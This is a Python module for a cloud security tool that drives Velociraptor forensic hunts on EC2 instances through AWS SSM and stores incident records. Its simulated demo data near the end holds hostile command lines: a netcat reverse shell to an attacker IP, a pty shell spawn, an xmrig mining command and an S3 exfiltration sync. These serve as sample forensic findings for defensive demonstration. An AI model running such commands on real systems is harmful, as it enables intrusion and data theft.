"""
C.I.R.A Forensics - Velociraptor Integration (Phase 3)

Velociraptor is a DFIR (Digital Forensics & Incident Response) tool.
When C.I.R.A detects a critical security finding, this module:
  1. Deploys the Velociraptor agent on the affected EC2 instance via AWS SSM
  2. Runs a VQL (Velociraptor Query Language) hunt to collect forensic artifacts
  3. Returns results to the C.I.R.A dashboard

Architecture:
  C.I.R.A (CSPM) -> critical finding -> VelociraptorIntegration -> SSM -> EC2 instance
  -> Velociraptor Server (self-hosted) -> forensic artifacts -> C.I.R.A DB

Requirements to enable:
  - Velociraptor server running (can be on EC2 or local VM)
  - Set in .env:
      VELOCIRAPTOR_URL=https://your-velo-server:8000
      VELOCIRAPTOR_API_KEY=your-api-key
  - EC2 instances must have SSM agent installed and IAM role with SSM permissions

References:
  https://docs.velociraptor.app/
  https://docs.velociraptor.app/docs/deployment/
"""

import os
import uuid
import json
import time
import shutil
import logging
import subprocess
import boto3
from datetime import datetime
from zoneinfo import ZoneInfo
_IL = ZoneInfo('Asia/Jerusalem')
def _now_il(): return datetime.now(_IL)
from enum import Enum
from typing import Dict, List, Optional
from dataclasses import dataclass, asdict

from dotenv import load_dotenv
load_dotenv()

logger = logging.getLogger(__name__)


# ============================================================================
# DB HELPERS
# ============================================================================

def _get_db_session():
    """Return a SQLAlchemy session, or None if DB is unavailable."""
    try:
        from sqlalchemy import create_engine
        from sqlalchemy.orm import sessionmaker
        from backend.api.models import Base
        url = (
            f"postgresql://{os.getenv('DB_USER')}:{os.getenv('DB_PASSWORD')}"
            f"@{os.getenv('DB_HOST')}:{os.getenv('DB_PORT')}/{os.getenv('DB_NAME')}"
        )
        engine = create_engine(url)
        Base.metadata.create_all(engine)
        return sessionmaker(bind=engine)()
    except Exception as e:
        logger.warning(f"[IR] DB unavailable, falling back to in-memory store: {e}")
        return None


# ============================================================================
# ENUMS & DATA CLASSES
# ============================================================================

class IRStatus(str, Enum):
    OPEN          = "open"
    INVESTIGATING = "investigating"
    RESOLVED      = "resolved"

class HuntType(str, Enum):
    QUICK     = "quick"      # Basic: processes, network connections, users
    FULL      = "full"       # Deep: filesystem, memory, registry, all artifacts
    NETWORK   = "network"    # Network only: connections, DNS, firewall
    PROCESSES = "processes"  # Running processes and loaded DLLs

# VQL artifacts to collect per hunt type.
# These are validated against a stock Velociraptor v0.76 install on Linux.
# `collect_client` rejects the whole hunt if any artifact name is unknown,
# so don't add names without confirming they resolve.
HUNT_ARTIFACTS = {
    HuntType.QUICK: [
        'Generic.System.Pstree',           # process tree (cross-platform)
        'Linux.Sys.Pslist',                # detailed process list w/ hashes
        'Linux.Network.Netstat',           # active network connections
        'Linux.Sys.LastUserLogin',         # recent logins (wtmp/btmp)
    ],
    HuntType.NETWORK: [
        'Linux.Network.Netstat',
        'Linux.Network.NetstatEnriched',   # connections + owning process
        'Generic.Network.InterfaceAddresses',
    ],
    HuntType.PROCESSES: [
        'Generic.System.Pstree',
        'Linux.Sys.Pslist',
        'Linux.Proc.Modules',              # loaded kernel modules
        'Linux.Sys.Crontab',               # persistence via cron
    ],
    HuntType.FULL: [
        'Generic.System.Pstree',
        'Linux.Sys.Pslist',
        'Linux.Network.Netstat',
        'Linux.Network.NetstatEnriched',
        'Linux.Sys.LastUserLogin',
        'Linux.Proc.Modules',
        'Linux.Sys.Crontab',
        'Linux.Sys.BashHistory',           # operator history (forensic gold)
        'Generic.Forensic.Timeline',
        'Linux.Forensics.Journal',         # systemd journal
    ],
}

@dataclass
class IRIncident:
    """Represents a single IR incident triggered by a finding"""
    incident_id: str
    instance_id: str
    finding_id: str
    reason: str
    status: IRStatus
    created_at: str
    updated_at: str
    hunt_type: str = HuntType.QUICK
    artifacts: Dict = None
    notes: str = ""

    def to_dict(self) -> Dict:
        d = asdict(self)
        d['status'] = self.status.value
        return d


# ============================================================================
# INCIDENT STORE - DB-backed with in-memory fallback
# ============================================================================
_incidents_fallback: Dict[str, IRIncident] = {}   # used only when DB is down


def _incident_to_db_row(incident: IRIncident):
    """Convert an IRIncident dataclass to a DB model instance."""
    from backend.api.models import IRIncident as IRIncidentDB
    return IRIncidentDB(
        id=incident.incident_id,
        instance_id=incident.instance_id,
        finding_id=incident.finding_id,
        reason=incident.reason,
        status=incident.status.value if isinstance(incident.status, IRStatus) else incident.status,
        hunt_type=incident.hunt_type.value if isinstance(incident.hunt_type, HuntType) else incident.hunt_type,
        artifacts=incident.artifacts or {},
        notes=incident.notes or '',
        created_at=datetime.fromisoformat(incident.created_at) if isinstance(incident.created_at, str) else incident.created_at,
        updated_at=datetime.fromisoformat(incident.updated_at) if isinstance(incident.updated_at, str) else incident.updated_at,
    )


def _db_row_to_incident(row) -> IRIncident:
    """Convert a DB model row back to an IRIncident dataclass."""
    return IRIncident(
        incident_id=row.id,
        instance_id=row.instance_id,
        finding_id=row.finding_id or '',
        reason=row.reason or '',
        status=IRStatus(row.status),
        created_at=row.created_at.isoformat() if row.created_at else _now_il().isoformat(),
        updated_at=row.updated_at.isoformat() if row.updated_at else _now_il().isoformat(),
        hunt_type=row.hunt_type or HuntType.QUICK.value,
        artifacts=row.artifacts or {},
        notes=row.notes or '',
    )


# ============================================================================
# VELOCIRAPTOR INTEGRATION
# ============================================================================

class VelociraptorIntegration:
    """
    Connects C.I.R.A to a Velociraptor server for forensic response.

    When VELOCIRAPTOR_URL is not set, all methods operate in simulation mode
    so the rest of the system can still run and be demonstrated.
    """

    def __init__(self):
        # Velociraptor is driven via its own binary in API-client mode using
        # a generated api.config.yaml (mTLS, gRPC). The binary already ships
        # with the server install - no extra Python deps needed.
        self.api_config = os.getenv(
            'VELOCIRAPTOR_API_CONFIG',
            '/home/ubuntu/projects/C.I.R.A/velo/api.config.yaml',
        )
        self.binary = (
            os.getenv('VELOCIRAPTOR_BINARY')
            or shutil.which('velociraptor')
            or '/home/ubuntu/velociraptor'
        )
        # AWS SSM is still used as a fallback path when the target is an
        # EC2 instance with no Velociraptor agent enrolled yet.
        self.region   = os.getenv('AWS_REGION', 'us-east-1')
        self._ssm     = boto3.client('ssm', region_name=self.region)

    # ------------------------------------------------------------------------
    # CORE: drive the velociraptor binary
    # ------------------------------------------------------------------------

    def _query(self, vql: str, timeout: int = 60) -> List[Dict]:
        """
        Execute a VQL query through the velociraptor binary against the
        configured API endpoint. Returns the parsed JSON rows, or [] on
        any failure (errors logged at WARNING level - never raised, so a
        Velociraptor outage degrades gracefully into simulation mode).
        """
        if not (self.api_config and os.path.exists(self.api_config) and os.path.exists(self.binary)):
            return []
        try:
            proc = subprocess.run(
                [self.binary, '--api_config', self.api_config,
                 'query', vql, '--format', 'json'],
                capture_output=True, text=True, timeout=timeout,
            )
        except (FileNotFoundError, subprocess.TimeoutExpired) as e:
            logger.warning(f"[IR] velociraptor query failed: {e}")
            return []

        if proc.returncode != 0:
            logger.warning(f"[IR] velociraptor query rc={proc.returncode}: {proc.stderr.strip()[:300]}")
            return []
        if not proc.stdout.strip():
            return []
        try:
            data = json.loads(proc.stdout)
            return data if isinstance(data, list) else [data]
        except json.JSONDecodeError as e:
            logger.warning(f"[IR] velociraptor JSON decode failed: {e}")
            return []

    def is_connected(self) -> bool:
        """True iff a trivial VQL query round-trips through the API."""
        result = self._query("SELECT 1 AS ok FROM scope()", timeout=5)
        return bool(result) and result[0].get('ok') == 1

    def _resolve_client_id(self, instance_id: str) -> Optional[str]:
        """
        Map a CIRA instance_id to a Velociraptor client_id.

        Acceptance order:
          1. The id itself, if it already looks like a Velociraptor id (C.xxx)
          2. A client whose hostname matches `instance_id`
          3. A client whose labels contain `instance_id`
          4. None - caller should fall back to SSM or simulation.
        """
        if not instance_id:
            return None
        if instance_id.startswith('C.'):
            return instance_id

        clients = self._query(
            "SELECT client_id, os_info.hostname AS hostname, labels FROM clients()"
        )
        for c in clients:
            if c.get('hostname') == instance_id:
                return c['client_id']
            labels = c.get('labels') or []
            if isinstance(labels, list) and instance_id in labels:
                return c['client_id']
        return None

    # -------------------------------------------------------------------------
    # DEPLOY AGENT - three-tier resolution
    #   1. live Velociraptor client already enrolled  (real-mode)
    #   2. AWS EC2 instance reachable via SSM           (real-mode, install agent)
    #   3. neither                                       (simulation)
    # -------------------------------------------------------------------------

    def deploy_agent(self, instance_id: str, finding_id: str = '', reason: str = '') -> Dict:
        logger.info(f"[IR] Deploying Velociraptor agent on {instance_id}")

        incident_id = str(uuid.uuid4())[:8]
        now = _now_il().isoformat()

        incident = IRIncident(
            incident_id=incident_id,
            instance_id=instance_id,
            finding_id=finding_id,
            reason=reason,
            status=IRStatus.INVESTIGATING,
            created_at=now,
            updated_at=now,
            artifacts={},
        )

        # Path 1: already enrolled in Velociraptor
        if self.is_connected():
            client_id = self._resolve_client_id(instance_id)
            if client_id:
                # Tag the client with the CIRA incident so the analyst can
                # pivot in the Velociraptor GUI.
                self._query(
                    f"SELECT label_clients(client_id='{client_id}', "
                    f"labels=['cira-{incident_id}']) FROM scope()"
                )
                incident.notes = f'velo_client_id={client_id}'
                self._save_incident(incident)
                return {
                    'success':     True,
                    'simulation':  False,
                    'mode':        'velociraptor-enrolled',
                    'incident_id': incident_id,
                    'instance_id': instance_id,
                    'client_id':   client_id,
                    'message':     f'Velociraptor client {client_id} ready for hunt.',
                    'next_step':   f'POST /api/ir/hunt/{instance_id}',
                }

        # Path 2: try AWS SSM (EC2 with SSM agent)
        self._save_incident(incident)
        try:
            response = self._ssm.send_command(
                InstanceIds=[instance_id],
                DocumentName='AWS-RunShellScript',
                Parameters={'commands': self._build_install_command()},
                Comment=f'CIRA IR: Deploy Velociraptor for finding {finding_id}',
            )
            command_id = response['Command']['CommandId']
            logger.info(f"[IR] SSM command sent: {command_id}")
            return {
                'success':         True,
                'simulation':      False,
                'mode':            'ssm-install',
                'incident_id':     incident_id,
                'instance_id':     instance_id,
                'ssm_command_id':  command_id,
                'message':         f'Velociraptor agent deployment started on {instance_id}',
                'next_step':       f'POST /api/ir/hunt/{instance_id}',
            }
        except Exception as e:
            logger.warning(f"[IR] SSM deploy unavailable ({e}) - simulation mode")

        # Path 3: simulation fallback
        return {
            'success':     True,
            'simulation':  True,
            'mode':        'simulation',
            'incident_id': incident_id,
            'instance_id': instance_id,
            'message':     (
                'Simulation mode: no Velociraptor client matches '
                f'"{instance_id}" and SSM is unavailable. '
                'Start a Velociraptor client on the target host (or set '
                'VELOCIRAPTOR_API_CONFIG to a reachable server) for real artifacts.'
            ),
            'next_step':   f'POST /api/ir/hunt/{instance_id}',
        }

    # -------------------------------------------------------------------------
    # RUN HUNT
    # -------------------------------------------------------------------------

    def run_hunt(self, instance_id: str, hunt_type: str = 'quick') -> Dict:
        """
        Collect Velociraptor artifacts from the target.

        If a real Velociraptor client is enrolled for `instance_id`, this
        runs `collect_client(...)`, polls the resulting flow, and returns
        the actual artifact rows. Otherwise it falls back to the rich
        per-scenario simulation in `_simulate_hunt_results`.
        """
        logger.info(f"[IR] Running {hunt_type} hunt on {instance_id}")

        try:
            hunt_enum = HuntType(hunt_type)
        except ValueError:
            hunt_enum = HuntType.QUICK

        artifacts_to_collect = HUNT_ARTIFACTS[hunt_enum]
        incident = self._find_incident(instance_id)

        client_id = self._resolve_client_id(instance_id) if self.is_connected() else None

        if not client_id:
            # simulation
            sample_results = self._simulate_hunt_results(instance_id, hunt_enum)
            if incident:
                incident.artifacts  = sample_results
                incident.hunt_type  = hunt_type
                incident.updated_at = _now_il().isoformat()
                self._save_incident(incident)
            return {
                'success':            True,
                'simulation':         True,
                'mode':               'simulation',
                'instance_id':        instance_id,
                'hunt_type':          hunt_type,
                'artifacts_collected': artifacts_to_collect,
                'results':            sample_results,
                'message':            'Simulation mode - sample forensic data returned',
            }

        # real collection via Velociraptor
        # collect_client is a VQL *function*, not a plugin - must be bound
        # via LET, then the resulting flow object queried with SELECT.
        artifacts_json = json.dumps(artifacts_to_collect)
        flow_rows = self._query(
            f"LET F <= collect_client(client_id='{client_id}', artifacts={artifacts_json}) "
            f"SELECT flow_id FROM F"
        )
        if not flow_rows or not flow_rows[0].get('flow_id'):
            logger.warning("[IR] collect_client returned no flow_id - simulating")
            return self._fallback_simulation(instance_id, hunt_enum, artifacts_to_collect, incident, hunt_type)

        flow_id = flow_rows[0]['flow_id']

        # Poll until FINISHED / ERROR (max 90s - keeps the API call snappy).
        # `flows()` exposes the flow id as `session_id`, not `flow_id`.
        deadline = time.monotonic() + 90
        final_state = 'RUNNING'
        while time.monotonic() < deadline:
            status = self._query(
                f"SELECT state, total_collected_rows FROM "
                f"flows(client_id='{client_id}') "
                f"WHERE session_id='{flow_id}'"
            )
            if status and status[0].get('state') in ('FINISHED', 'ERROR'):
                final_state = status[0]['state']
                break
            time.sleep(2)

        # Pull artifact rows. Each artifact's results live in its own source.
        results: Dict = {
            'simulation':   False,
            'flow_id':      flow_id,
            'client_id':    client_id,
            'state':        final_state,
            'collected_at': _now_il().isoformat(),
            'hunt_type':    hunt_enum.value,
            'instance_id':  instance_id,
        }
        for artifact in artifacts_to_collect:
            rows = self._query(
                f"SELECT * FROM source(client_id='{client_id}', "
                f"flow_id='{flow_id}', artifact='{artifact}') LIMIT 200",
                timeout=30,
            )
            results[artifact] = rows

        if incident:
            incident.artifacts  = results
            incident.hunt_type  = hunt_type
            incident.updated_at = _now_il().isoformat()
            self._save_incident(incident)

        return {
            'success':           True,
            'simulation':        False,
            'mode':              'velociraptor',
            'instance_id':       instance_id,
            'client_id':         client_id,
            'flow_id':           flow_id,
            'state':             final_state,
            'hunt_type':         hunt_type,
            'artifacts_collected': artifacts_to_collect,
            'results':           results,
            'message':           f'Hunt {flow_id} {final_state.lower()} on {client_id}',
            'next_step':         f'GET /api/ir/results/{instance_id}',
        }

    def _fallback_simulation(self, instance_id, hunt_enum, artifacts, incident, hunt_type):
        sample = self._simulate_hunt_results(instance_id, hunt_enum)
        if incident:
            incident.artifacts  = sample
            incident.hunt_type  = hunt_type
            incident.updated_at = _now_il().isoformat()
            self._save_incident(incident)
        return {
            'success':    True,
            'simulation': True,
            'mode':       'simulation-fallback',
            'instance_id': instance_id,
            'hunt_type':  hunt_type,
            'artifacts_collected': artifacts,
            'results':    sample,
            'message':    f'Simulation fallback: real hunt failed for {instance_id}',
        }

    # -------------------------------------------------------------------------
    # GET ARTIFACTS
    # -------------------------------------------------------------------------

    def get_artifacts(self, instance_id: str) -> Dict:
        """Return collected forensic artifacts for an instance"""
        incident = self._find_incident(instance_id)

        if not incident:
            return {
                'instance_id': instance_id,
                'found': False,
                'message': 'No IR incident found for this instance. Run deploy first.'
            }

        return {
            'instance_id': instance_id,
            'incident_id': incident.incident_id,
            'status': incident.status.value,
            'finding_id': incident.finding_id,
            'hunt_type': incident.hunt_type,
            'artifacts': incident.artifacts or {},
            'created_at': incident.created_at,
            'updated_at': incident.updated_at,
        }

    # -------------------------------------------------------------------------
    # LIST INCIDENTS
    # -------------------------------------------------------------------------

    def list_incidents(self, status_filter: str = 'all') -> List[Dict]:
        """Return list of all IR incidents from DB (fallback: in-memory)."""
        session = _get_db_session()
        if session:
            try:
                from backend.api.models import IRIncident as IRIncidentDB
                from sqlalchemy import desc as sa_desc
                q = session.query(IRIncidentDB)
                if status_filter != 'all':
                    q = q.filter(IRIncidentDB.status == status_filter)
                rows = q.order_by(sa_desc(IRIncidentDB.created_at)).all()
                session.close()
                return [_db_row_to_incident(r).to_dict() for r in rows]
            except Exception as e:
                logger.error(f"[IR] list_incidents DB error: {e}")
                session.close()
        # fallback
        incidents = list(_incidents_fallback.values())
        if status_filter != 'all':
            incidents = [i for i in incidents if i.status.value == status_filter]
        incidents.sort(key=lambda x: x.created_at, reverse=True)
        return [i.to_dict() for i in incidents]

    # -------------------------------------------------------------------------
    # RESOLVE INCIDENT
    # -------------------------------------------------------------------------

    def resolve_incident(self, incident_id: str, notes: str = '') -> Dict:
        """Mark an incident as resolved in DB (fallback: in-memory)."""
        session = _get_db_session()
        if session:
            try:
                from backend.api.models import IRIncident as IRIncidentDB
                row = session.query(IRIncidentDB).filter_by(id=incident_id).first()
                if not row:
                    session.close()
                    return {'success': False, 'error': f'Incident {incident_id} not found'}
                row.status     = IRStatus.RESOLVED.value
                row.notes      = notes
                row.updated_at = _now_il()
                session.commit()
                session.close()
                return {'success': True, 'incident_id': incident_id, 'status': 'resolved',
                        'message': f'Incident {incident_id} marked as resolved'}
            except Exception as e:
                logger.error(f"[IR] resolve_incident DB error: {e}")
                session.close()
        # fallback
        if incident_id not in _incidents_fallback:
            return {'success': False, 'error': f'Incident {incident_id} not found'}
        _incidents_fallback[incident_id].status     = IRStatus.RESOLVED
        _incidents_fallback[incident_id].notes      = notes
        _incidents_fallback[incident_id].updated_at = _now_il().isoformat()
        return {'success': True, 'incident_id': incident_id, 'status': 'resolved',
                'message': f'Incident {incident_id} marked as resolved'}

    # -------------------------------------------------------------------------
    # HELPERS
    # -------------------------------------------------------------------------

    def _save_incident(self, incident: IRIncident):
        """Persist an incident to DB, falling back to in-memory dict."""
        session = _get_db_session()
        if session:
            try:
                from backend.api.models import IRIncident as IRIncidentDB
                existing = session.query(IRIncidentDB).filter_by(id=incident.incident_id).first()
                if existing:
                    existing.status     = incident.status.value if isinstance(incident.status, IRStatus) else incident.status
                    existing.hunt_type  = incident.hunt_type.value if isinstance(incident.hunt_type, HuntType) else incident.hunt_type
                    existing.artifacts  = incident.artifacts or {}
                    existing.notes      = incident.notes or ''
                    existing.updated_at = _now_il()
                else:
                    session.add(_incident_to_db_row(incident))
                session.commit()
                session.close()
                return
            except Exception as e:
                logger.error(f"[IR] _save_incident DB error: {e}")
                session.close()
        # fallback to in-memory
        _incidents_fallback[incident.incident_id] = incident

    def _find_incident(self, instance_id: str) -> Optional[IRIncident]:
        """Find the most recent non-resolved incident for an instance (DB-backed)."""
        session = _get_db_session()
        if session:
            try:
                from backend.api.models import IRIncident as IRIncidentDB
                from sqlalchemy import desc as sa_desc
                row = (
                    session.query(IRIncidentDB)
                    .filter(
                        IRIncidentDB.instance_id == instance_id,
                        IRIncidentDB.status != IRStatus.RESOLVED.value,
                    )
                    .order_by(sa_desc(IRIncidentDB.created_at))
                    .first()
                )
                session.close()
                return _db_row_to_incident(row) if row else None
            except Exception as e:
                logger.error(f"[IR] _find_incident DB error: {e}")
                session.close()
        # fallback
        matches = [
            i for i in _incidents_fallback.values()
            if i.instance_id == instance_id and i.status != IRStatus.RESOLVED
        ]
        return sorted(matches, key=lambda x: x.created_at, reverse=True)[0] if matches else None

    def _build_install_command(self) -> List[str]:
        """
        SSM shell script that installs the Velociraptor agent on a target
        EC2 instance and points it at the configured frontend URL. Used only
        when the target isn't already enrolled - the local-host demo path
        skips this entirely.

        Reads VELOCIRAPTOR_FRONTEND_URL (e.g. wss://<your-server>:8000/) from
        the environment so the same code works for any deployment.
        """
        server = os.getenv('VELOCIRAPTOR_FRONTEND_URL', 'wss://127.0.0.1:8000/')
        return [
            '#!/bin/bash',
            'set -e',
            f'echo "CIRA IR: installing Velociraptor agent (server={server})"',
            'curl -L https://github.com/Velocidex/velociraptor/releases/latest/download/velociraptor-linux-amd64 -o /tmp/velociraptor',
            'chmod +x /tmp/velociraptor',
            f'/tmp/velociraptor config client --server_url {server} > /tmp/velociraptor.config.yaml',
            '/tmp/velociraptor --config /tmp/velociraptor.config.yaml service install',
            'echo "CIRA IR: Velociraptor agent installed"',
        ]

    def _simulate_hunt_results(self, instance_id: str, hunt_type: HuntType) -> Dict:
        """Return simulated forensic artifacts for demo purposes"""
        from datetime import timedelta
        now = _now_il()

        # TechCorp demo scenario - rich attack artifacts for the known demo instance
        if instance_id == 'i-0abcdef123456789a':
            return {
                'simulation': True,
                'instance_id': instance_id,
                'hunt_type': hunt_type.value,
                'collected_at': now.isoformat(),
                'processes': [
                    {'pid': 1,    'name': 'systemd',   'user': 'root',   'cmdline': '/sbin/init'},
                    {'pid': 889,  'name': 'sshd',      'user': 'root',   'cmdline': '/usr/sbin/sshd -D'},
                    {'pid': 2341, 'name': 'xmrig',     'user': 'root',   'cmdline': './xmrig --url pool.minexmr.com:443 --user 49LJXPGsrPdgCR1QWqng --pass x --algo rx/0 -t 8'},
                    {'pid': 2342, 'name': 'nc',        'user': 'ubuntu', 'cmdline': 'nc -e /bin/bash 185.220.101.47 4444'},
                    {'pid': 3101, 'name': 'python3',   'user': 'ubuntu', 'cmdline': "python3 -c \"import pty; pty.spawn('/bin/bash')\""},
                    {'pid': 3205, 'name': 'aws',       'user': 'ubuntu', 'cmdline': 'aws s3 sync s3://techcorp-customer-data-2024 /tmp/.exfil/ --quiet'},
                ],
                'network_connections': [
                    {'local': '0.0.0.0:22',          'remote': '0.0.0.0:0',               'state': 'LISTEN',      'pid': 889,  'risk': 'HIGH - port 22 open to 0.0.0.0/0'},
                    {'local': '10.0.1.50:22',         'remote': '185.220.101.47:49201',    'state': 'ESTABLISHED', 'pid': 889,  'risk': 'HIGH - active SSH from Tor exit node'},
                    {'local': '10.0.1.50:45012',      'remote': '144.76.119.56:443',       'state': 'ESTABLISHED', 'pid': 2341, 'risk': 'HIGH - xmrig mining pool (minexmr.com)'},
                    {'local': '10.0.1.50:4444',       'remote': '185.220.101.47:57022',    'state': 'ESTABLISHED', 'pid': 2342, 'risk': 'INVESTIGATE - reverse shell to attacker C2'},
                    {'local': '10.0.1.50:51888',      'remote': '52.217.12.100:443',       'state': 'ESTABLISHED', 'pid': 3205, 'risk': 'INVESTIGATE - S3 data exfiltration in progress'},
                ],
                'recent_logins': [
                    {'user': 'root',   'from': '185.220.101.47', 'time': (now - timedelta(minutes=50)).isoformat()},
                    {'user': 'ubuntu', 'from': '185.220.101.47', 'time': (now - timedelta(minutes=42)).isoformat()},
                    {'user': 'ubuntu', 'from': '185.220.101.47', 'time': (now - timedelta(minutes=12)).isoformat()},
                ],
                'suspicious_indicators': [
                    'Crypto miner xmrig running as root - PID 2341, 8 threads at 100% CPU',
                    'Active reverse shell to attacker C2 185.220.101.47:4444 - PID 2342',
                    'Root SSH login from Tor exit node 185.220.101.47 (T-50 min)',
                    'S3 data exfiltration in progress: aws s3 sync to /tmp/.exfil/ - PID 3205',
                    'Outbound connection to known Monero mining pool 144.76.119.56:443',
                    'Port 22 open to 0.0.0.0/0 - matches finding AWS_EC2_001',
                    'IAM credentials in process environment (backup-svc keys)',
                ],
            }

        # Generic simulation for non-demo instances
        return {
            'simulation': True,
            'instance_id': instance_id,
            'hunt_type': hunt_type.value,
            'collected_at': now.isoformat(),
            'processes': [
                {'pid': 1,    'name': 'systemd',  'user': 'root',   'cmdline': '/sbin/init'},
                {'pid': 1234, 'name': 'sshd',     'user': 'root',   'cmdline': '/usr/sbin/sshd -D'},
                {'pid': 5678, 'name': 'python3',  'user': 'ubuntu', 'cmdline': 'python3 api.py'},
            ],
            'network_connections': [
                {'local': '0.0.0.0:22',   'remote': '0.0.0.0:0',         'state': 'LISTEN',      'pid': 1234, 'risk': 'HIGH - open to internet'},
                {'local': '0.0.0.0:5000', 'remote': '0.0.0.0:0',         'state': 'LISTEN',      'pid': 5678, 'risk': 'MEDIUM'},
                {'local': '10.0.1.5:22',  'remote': '203.0.113.42:4122',  'state': 'ESTABLISHED', 'pid': 1234, 'risk': 'INVESTIGATE - external SSH session'},
            ],
            'recent_logins': [
                {'user': 'ubuntu', 'from': '203.0.113.42', 'time': now.isoformat()},
            ],
            'suspicious_indicators': [
                'SSH connection from external IP 203.0.113.42',
                'Port 22 open to 0.0.0.0/0 (matches finding AWS_EC2_001)',
            ],
        }
